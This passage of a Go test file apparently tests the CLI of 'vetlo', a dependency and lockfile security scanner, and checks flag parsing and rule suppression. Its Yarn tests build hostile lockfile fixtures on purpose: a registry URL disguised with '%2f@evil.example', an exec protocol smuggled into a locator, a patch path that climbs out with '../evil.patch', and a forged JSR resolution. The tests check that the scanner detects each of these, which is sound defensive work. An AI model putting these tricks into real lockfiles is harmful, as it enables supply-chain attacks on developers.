			t.Fatalf("%v exited %d, want 2", args, code)
		}
		if strings.Contains(errOut.String(), "requires a value") {
			t.Fatalf("%v misleadingly claimed requires a value: %q", args, errOut.String())
		}
		if !strings.Contains(errOut.String(), "flag provided but not defined") {
			t.Fatalf("%v expected flag provided but not defined, got: %q", args, errOut.String())
		}
	}

	// Trailing -h after positional arg must still show help and exit 0.
	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", dir, "-h"}, &out, &errOut); code != 0 {
		t.Fatalf("check <dir> -h exited %d, want 0 (stderr=%q)", code, errOut.String())
	}
}

func TestDiffValidatesFlagsAndConfigBeforeOpeningRepo(t *testing.T) {
	nonGitDir := t.TempDir()
	badCfg := filepath.Join(t.TempDir(), "bad.json")
	if err := os.WriteFile(badCfg, []byte(`{"unknown_field": true}`), 0o644); err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		name    string
		args    []string
		wantErr string
	}{
		{"invalid min-age", []string{"diff", "--repo", nonGitDir, "--min-age", "bogus"}, "invalid duration"},
		{"invalid fail-on", []string{"diff", "--repo", nonGitDir, "--fail-on", "bogus"}, "invalid severity"},
		{"invalid config", []string{"diff", "--repo", nonGitDir, "--config", badCfg}, "parse config JSON"},
	}
	for _, tc := range cases {
		var out, errOut bytes.Buffer
		code := run(tc.args, &out, &errOut)
		if code != 2 {
			t.Errorf("%s: exited %d, want 2 (stderr=%q)", tc.name, code, errOut.String())
		}
		if !strings.Contains(errOut.String(), tc.wantErr) {
			t.Errorf("%s: stderr=%q, want substring %q", tc.name, errOut.String(), tc.wantErr)
		}
		if strings.Contains(errOut.String(), "diff failed") {
			t.Errorf("%s: opened repo before validating CLI flag/config: %q", tc.name, errOut.String())
		}
	}
}

func TestPreFilterCoveragePreservedWhenVLT014Suppressed(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "package-lock.json"), []byte("{corrupt json"), 0o644); err != nil {
		t.Fatal(err)
	}
	cfgPath := filepath.Join(t.TempDir(), "allow-vlt014.json")
	if err := os.WriteFile(cfgPath, []byte(`{"allow_rules": ["VLT014"]}`), 0o644); err != nil {
		t.Fatal(err)
	}

	var out, errOut bytes.Buffer
	code := run([]string{"check", dir, "--offline", "--config", cfgPath, "--format", "json"}, &out, &errOut)
	if code != 0 {
		t.Fatalf("check with suppressed VLT014 exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	var sum report.Summary
	if err := json.Unmarshal(out.Bytes(), &sum); err != nil {
		t.Fatalf("unmarshal check JSON: %v\n%s", err, out.String())
	}
	if sum.SuppressedFindings == 0 {
		t.Fatalf("expected VLT014 to be suppressed, got suppressed=0")
	}
	if sum.Checks["lockfiles"].Status != "failed" {
		t.Fatalf("suppressing VLT014 must NOT hide failed lockfile coverage: got %+v", sum.Checks["lockfiles"])
	}

	// Same check for vetlo diff when base .vetlo.json suppresses VLT014.
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	repo := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = repo
		if o, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, o)
		}
	}
	mustGit("init", "-b", "main")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")
	if err := os.WriteFile(filepath.Join(repo, ".vetlo.json"), []byte(`{"allow_rules": ["VLT014"]}`), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "base")

	mustGit("checkout", "-b", "feat")
	if err := os.WriteFile(filepath.Join(repo, "package-lock.json"), []byte("{corrupt json"), 0o644); err != nil {
		t.Fatal(err)
	}
	mustGit("add", ".")
	mustGit("commit", "-m", "add corrupt lockfile")

	out.Reset()
	errOut.Reset()
	code = run([]string{"diff", "--repo", repo, "--offline", "--format", "json", "main...feat"}, &out, &errOut)
	if code != 0 {
		t.Fatalf("diff with suppressed VLT014 exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	var diffSum report.Summary
	if err := json.Unmarshal(out.Bytes(), &diffSum); err != nil {
		t.Fatalf("unmarshal diff JSON: %v\n%s", err, out.String())
	}
	if diffSum.Checks["lockfiles"].Status != "failed" {
		t.Fatalf("diff: suppressing VLT014 must NOT hide failed lockfile coverage: got %+v", diffSum.Checks["lockfiles"])
	}
}

func TestCLIUsageAndRulesDocsAlignment(t *testing.T) {
	var out, errOut bytes.Buffer
	if code := run([]string{"--help"}, &out, &errOut); code != 0 {
		t.Fatalf("--help exited %d", code)
	}
	usage := out.String()
	for _, want := range []string{"target", "diff only:", "--repo <dir>"} {
		if !strings.Contains(usage, want) {
			t.Errorf("usage missing %q:\n%s", want, usage)
		}
	}

	out.Reset()
	errOut.Reset()
	if code := run([]string{"rules"}, &out, &errOut); code != 0 {
		t.Fatalf("rules exited %d", code)
	}
	rules := out.String()
	for _, want := range []string{"low/med/high", "med/high/crit", ".pnpmfile.mjs", "pnpm-workspace.yaml", ".gitmodules", ".husky/", "opencode.json", ".codex/config.toml", ".zed/settings.json"} {
		if !strings.Contains(rules, want) {
			t.Errorf("rules output missing %q:\n%s", want, rules)
		}
	}
}

func TestReorderFlagsDoubleDashDelimiter(t *testing.T) {
	// Unit-test reorderFlags + flag.FlagSet.Parse for trailing `--` and post-`--` dash operands.
	parseWithReorder := func(args []string) ([]string, bool, error) {
		fs := flag.NewFlagSet("check", flag.ContinueOnError)
		fs.SetOutput(&bytes.Buffer{})
		flags := bindCommonFlags(fs)
		reordered, err := reorderFlags(args, fs)
		if err != nil {
			return nil, false, err
		}
		if err := fs.Parse(reordered); err != nil {
			return nil, false, err
		}
		return fs.Args(), flags.offline, nil
	}

	gotArgs, offline, err := parseWithReorder([]string{"--offline", ".", "--"})
	if err != nil {
		t.Fatalf("parseWithReorder(--offline . --) failed: %v", err)
	}
	if !offline || len(gotArgs) != 1 || gotArgs[0] != "." {
		t.Fatalf("parseWithReorder(--offline . --) = args=%v offline=%v, want [.] true", gotArgs, offline)
	}

	gotArgs, offline, err = parseWithReorder([]string{".", "--", "--not-a-flag"})
	if err != nil {
		t.Fatalf("parseWithReorder(. -- --not-a-flag) failed: %v", err)
	}
	if offline || len(gotArgs) != 2 || gotArgs[0] != "." || gotArgs[1] != "--not-a-flag" {
		t.Fatalf("parseWithReorder(. -- --not-a-flag) = args=%v offline=%v, want [. --not-a-flag] false", gotArgs, offline)
	}

	gotArgs, offline, err = parseWithReorder([]string{"--offline", "--"})
	if err != nil {
		t.Fatalf("parseWithReorder(--offline --) failed: %v", err)
	}
	if !offline || len(gotArgs) != 0 {
		t.Fatalf("parseWithReorder(--offline --) = args=%v offline=%v, want [] true", gotArgs, offline)
	}

	// End-to-end CLI tests:
	cleanDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(cleanDir, "README.md"), []byte("# Clean\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	var out, errOut bytes.Buffer
	if code := run([]string{"check", "--offline", "--no-color", cleanDir, "--"}, &out, &errOut); code != 0 {
		t.Fatalf("vetlo check --offline <dir> -- exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}
	if !strings.Contains(out.String(), "PASS") {
		t.Errorf("expected PASS for trailing -- invocation, got:\n%s", out.String())
	}

	out.Reset()
	errOut.Reset()
	if code := run([]string{"check", cleanDir, "--offline", "--no-color", "--"}, &out, &errOut); code != 0 {
		t.Fatalf("vetlo check <dir> --offline -- exited %d, want 0\nstdout:\n%s\nstderr:\n%s", code, out.String(), errOut.String())
	}

	// `vetlo check <dir> -- --not-a-flag` must treat `--not-a-flag` as an extra positional
	// operand (never reporting `--` as an extra operand or failing with unknown flag).
	out.Reset()
	errOut.Reset()
	code := run([]string{"check", cleanDir, "--", "--not-a-flag"}, &out, &errOut)
	if code != 2 {
		t.Fatalf("vetlo check <dir> -- --not-a-flag exited %d, want 2 (stderr=%q)", code, errOut.String())
	}
	stderr := errOut.String()
	if !strings.Contains(stderr, "unexpected extra arguments: [--not-a-flag]") {
		t.Errorf("expected only [--not-a-flag] as extra argument, got stderr=%q", stderr)
	}
	if strings.Contains(stderr, "flag provided but not defined") {
		t.Errorf("operand after -- was parsed as a flag: stderr=%q", stderr)
	}

	// `vetlo check --offline -- --not-a-flag` must treat `--not-a-flag` as target path, not an unknown flag.
	out.Reset()
	errOut.Reset()
	code = run([]string{"check", "--offline", "--", "--not-a-flag"}, &out, &errOut)
	if code != 2 {
		t.Fatalf("vetlo check --offline -- --not-a-flag exited %d, want 2 (stderr=%q)", code, errOut.String())
	}
	if strings.Contains(errOut.String(), "flag provided but not defined") {
		t.Errorf("target after -- was parsed as a flag: stderr=%q", errOut.String())
	}
}

func TestYarnReviewFindingsCLI(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git not available")
	}
	const sha = "71a831146ee02732b4a61d2d3c11204564753454"
	runJSON := func(args ...string) (int, report.Summary) {
		t.Helper()
		var out, errOut bytes.Buffer
		code := run(append(args, "--offline", "--no-cache", "--format", "json"), &out, &errOut)
		var sum report.Summary
		if err := json.Unmarshal(out.Bytes(), &sum); err != nil {
			t.Fatalf("unmarshal JSON for %v (code=%d): %v\nstdout:\n%s\nstderr:\n%s", args, code, err, out.String(), errOut.String())
		}
		return code, sum
	}
	writeFile := func(dir, name, content string) {
		t.Helper()
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}

	// Finding 1: spoofed %2f@ in check (HIGH VLT004) and diff (CRITICAL VLT004), benign /@scope%2fname/ passes.
	for _, host := range []string{"registry.npmjs.org", "registry.yarnpkg.com"} {
		repo := t.TempDir()
		mustGit := func(args ...string) {
			t.Helper()
			cmd := exec.Command("git", args...)
			cmd.Dir = repo
			if o, err := cmd.CombinedOutput(); err != nil {
				t.Fatalf("git %v failed: %v\n%s", args, err, o)
			}
		}
		mustGit("init", "-b", "main")
		mustGit("config", "user.email", "test@example.com")
		mustGit("config", "user.name", "Test")
		mustGit("config", "commit.gpgsign", "false")
		writeFile(repo, "yarn.lock", "# yarn lockfile v1\n\n\n\"@evil.example/pkg@^1.0.0\":\n  version \"1.0.0\"\n  resolved \"https://"+host+"/@evil.example/pkg/-/pkg-1.0.0.tgz#"+sha+"\"\n  integrity sha512-abc==\n")
		mustGit("add", ".")
		mustGit("commit", "-m", "base")

		mustGit("checkout", "-b", "pr")
		writeFile(repo, "yarn.lock", "# yarn lockfile v1\n\n\n\"@evil.example/pkg@^1.0.0\":\n  version \"1.0.0\"\n  resolved \"https://"+host+"%2f@evil.example/pkg/-/pkg-1.0.0.tgz#"+sha+"\"\n  integrity sha512-abc==\n")
		mustGit("add", ".")
		mustGit("commit", "-m", "swap to spoofed userinfo")

		code, checkSum := runJSON("check", repo)
		if code != 1 || len(checkSum.Findings) != 1 || checkSum.Findings[0].RuleID != "VLT004" || checkSum.Findings[0].Severity != finding.SeverityHigh {
			t.Fatalf("%s check: want exit 1 with HIGH VLT004, got code=%d findings=%+v", host, code, checkSum.Findings)
		}

		code, diffSum := runJSON("diff", "--repo", repo, "main..pr")
		if code != 1 || len(diffSum.Findings) != 1 || diffSum.Findings[0].RuleID != "VLT004" || diffSum.Findings[0].Severity != finding.SeverityCritical || !strings.Contains(diffSum.Findings[0].Title, "Package source changed") {
			t.Fatalf("%s diff: want exit 1 with CRITICAL same-version source swap VLT004, got code=%d findings=%+v", host, code, diffSum.Findings)
		}
	}

	benignDir := t.TempDir()
	writeFile(benignDir, "yarn.lock", "# yarn lockfile v1\n\n\n\"@scope/name@^1.0.0\":\n  version \"1.0.0\"\n  resolved \"https://registry.npmjs.org/@scope%2fname/-/name-1.0.0.tgz#"+sha+"\"\n")
	if code, sum := runJSON("check", benignDir); code != 0 || len(sum.Findings) != 0 {
		t.Fatalf("benign encoded scope check: want exit 0 and 0 findings, got code=%d findings=%+v", code, sum.Findings)
	}

	// Findings 2 & 3: non-workspace ::locator=, escaping patch path, and patch wrapping local under npm fail closed with HIGH VLT014.
	for name, body := range map[string]string{
		"exec locator":          "\"x@file:./x::locator=evil%40exec%3A./p.js\":\n  version: 1.0.0\n  resolution: \"x@file:./x#./x::hash=3bef76&locator=evil%40exec%3A./p.js\"\n  languageName: node\n  linkType: hard\n",
		"escaping patch path":   "\"x@patch:x@npm%3A1.0.0#../evil.patch\":\n  version: 1.0.0\n  resolution: \"x@patch:x@npm%3A1.0.0#../evil.patch::version=1.0.0&hash=b5f058\"\n  languageName: node\n  linkType: hard\n",
		"patch file under npm":  "\"x@patch:x@npm%3A^1.0.0#./x.patch\":\n  version: 1.0.0\n  resolution: \"x@patch:x@file%3A./x#./x.patch::version=1.0.0&hash=b5f058\"\n  languageName: node\n  linkType: hard\n",
		"patch other workspace": "\"x@patch:x@npm%3A^1.0.0#./x.patch\":\n  version: 0.0.0-use.local\n  resolution: \"x@patch:y@workspace%3Apackages/y#./x.patch::version=0.0.0-use.local&hash=b5f058\"\n  languageName: node\n  linkType: hard\n",
	} {
		dir := t.TempDir()
		writeFile(dir, "yarn.lock", "__metadata:\n  version: 8\n  cacheKey: 10c0\n\n"+body)
		code, sum := runJSON("check", dir)
		if code != 1 || len(sum.Findings) != 1 || sum.Findings[0].RuleID != "VLT014" || sum.Findings[0].Severity != finding.SeverityHigh {
			t.Fatalf("%s: want exit 1 with HIGH VLT014, got code=%d findings=%+v", name, code, sum.Findings)
		}
	}

	// Finding 4: valid Yarn 4.9+ @std/assert@jsr:1.0.19 passes with 0 findings; forged mismatch triggers CRITICAL VLT004.
	sumHex := "10c0/" + strings.Repeat("a", 128)
	jsrOKDir := t.TempDir()
	writeFile(jsrOKDir, "yarn.lock", "__metadata:\n  version: 8\n  cacheKey: 10c0\n\n\"@std/assert@jsr:^1.0.0\":\n  version: 1.0.19\n  resolution: \"@std/assert@jsr:1.0.19\"\n  checksum: "+sumHex+"\n  languageName: node\n  linkType: hard\n")
	if code, sum := runJSON("check", jsrOKDir); code != 0 || len(sum.Findings) != 0 {
		t.Fatalf("valid Yarn 4.9+ JSR check: want exit 0 and 0 findings, got code=%d findings=%+v", code, sum.Findings)
	}

	jsrBadDir := t.TempDir()
	writeFile(jsrBadDir, "yarn.lock", "__metadata:\n  version: 8\n  cacheKey: 10c0\n\n\"@std/assert@jsr:^1.0.0\":\n  version: 1.0.19\n  resolution: \"@evil/assert@jsr:1.0.19\"\n  checksum: "+sumHex+"\n  languageName: node\n  linkType: hard\n")
	if code, sum := runJSON("check", jsrBadDir); code != 1 || len(sum.Findings) != 1 || sum.Findings[0].RuleID != "VLT004" || sum.Findings[0].Severity != finding.SeverityCritical {
		t.Fatalf("forged Yarn 4.9+ JSR check: want exit 1 with CRITICAL VLT004, got code=%d findings=%+v", code, sum.Findings)
	}

	// Finding 5: modified patch locator in vetlo diff triggers CRITICAL VLT004 (both checksum edit and deletion),
	// and patched-only cacheKey bump triggers HIGH VLT014.
	patchRepo := t.TempDir()
	mustGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = patchRepo
		if o, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, o)
		}
	}
	mustGit("init", "-b", "main")
	mustGit("config", "user.email", "test@example.com")
	mustGit("config", "user.name", "Test")
	mustGit("config", "commit.gpgsign", "false")
	sumA := strings.Repeat("a", 128)
	sumB := strings.Repeat("b", 128)
	sumC := strings.Repeat("c", 128)
	writeFile(patchRepo, "yarn.lock", "__metadata:\n  version: 8\n  cacheKey: 8\n\n\"ms@patch:ms@npm%3A^2.0.0#./ms.patch\":\n  version: 2.1.3\n  resolution: \"ms@patch:ms@npm%3A2.1.3#./ms.patch::version=2.1.3&hash=b5f058\"\n  checksum: 8/"+sumA+"\n  languageName: node\n  linkType: hard\n")
	mustGit("add", ".")
	mustGit("commit", "-m", "base")

	mustGit("checkout", "-b", "edit-patch")
	writeFile(patchRepo, "yarn.lock", "__metadata:\n  version: 8\n  cacheKey: 8\n\n\"ms@patch:ms@npm%3A^2.0.0#./ms.patch\":\n  version: 2.1.3\n  resolution: \"ms@patch:ms@npm%3A2.1.3#./ms.patch::version=2.1.3&hash=deadbe\"\n  checksum: 8/"+sumB+"\n  languageName: node\n  linkType: hard\n")
	mustGit("add", ".")
	mustGit("commit", "-m", "edit patch")
	if code, sum := runJSON("diff", "--repo", patchRepo, "main..edit-patch"); code != 1 || len(sum.Findings) != 1 || sum.Findings[0].RuleID != "VLT004" || sum.Findings[0].Severity != finding.SeverityCritical {
		t.Fatalf("edited patch diff: want exit 1 with CRITICAL VLT004, got code=%d findings=%+v", code, sum.Findings)
	}

	mustGit("checkout", "-b", "edit-patch-drop-sum", "main")
	writeFile(patchRepo, "yarn.lock", "__metadata:\n  version: 8\n  cacheKey: 8\n\n\"ms@patch:ms@npm%3A^2.0.0#./ms.patch\":\n  version: 2.1.3\n  resolution: \"ms@patch:ms@npm%3A2.1.3#./ms.patch::version=2.1.3&hash=deadbe\"\n  languageName: node\n  linkType: hard\n")
	mustGit("add", ".")
	mustGit("commit", "-m", "edit patch and delete checksum")
	if code, sum := runJSON("diff", "--repo", patchRepo, "main..edit-patch-drop-sum"); code != 1 || len(sum.Findings) != 1 || sum.Findings[0].RuleID != "VLT004" || sum.Findings[0].Severity != finding.SeverityCritical {
		t.Fatalf("edited patch + deleted checksum diff: want exit 1 with CRITICAL VLT004, got code=%d findings=%+v", code, sum.Findings)
	}

	mustGit("checkout", "-b", "bump-cache-key", "main")
	writeFile(patchRepo, "yarn.lock", "__metadata:\n  version: 8\n  cacheKey: 10c0\n\n\"ms@patch:ms@npm%3A^2.0.0#./ms.patch\":\n  version: 2.1.3\n  resolution: \"ms@patch:ms@npm%3A2.1.3#./ms.patch::version=2.1.3&hash=b5f058\"\n  checksum: 10c0/"+sumC+"\n  languageName: node\n  linkType: hard\n")
	mustGit("add", ".")
	mustGit("commit", "-m", "bump cacheKey on patched-only lockfile")
	if code, sum := runJSON("diff", "--repo", patchRepo, "main..bump-cache-key"); code != 1 || len(sum.Findings) != 1 || sum.Findings[0].RuleID != "VLT014" || sum.Findings[0].Severity != finding.SeverityHigh {
		t.Fatalf("patched-only cacheKey bump diff: want exit 1 with HIGH VLT014, got code=%d findings=%+v", code, sum.Findings)
	}
}
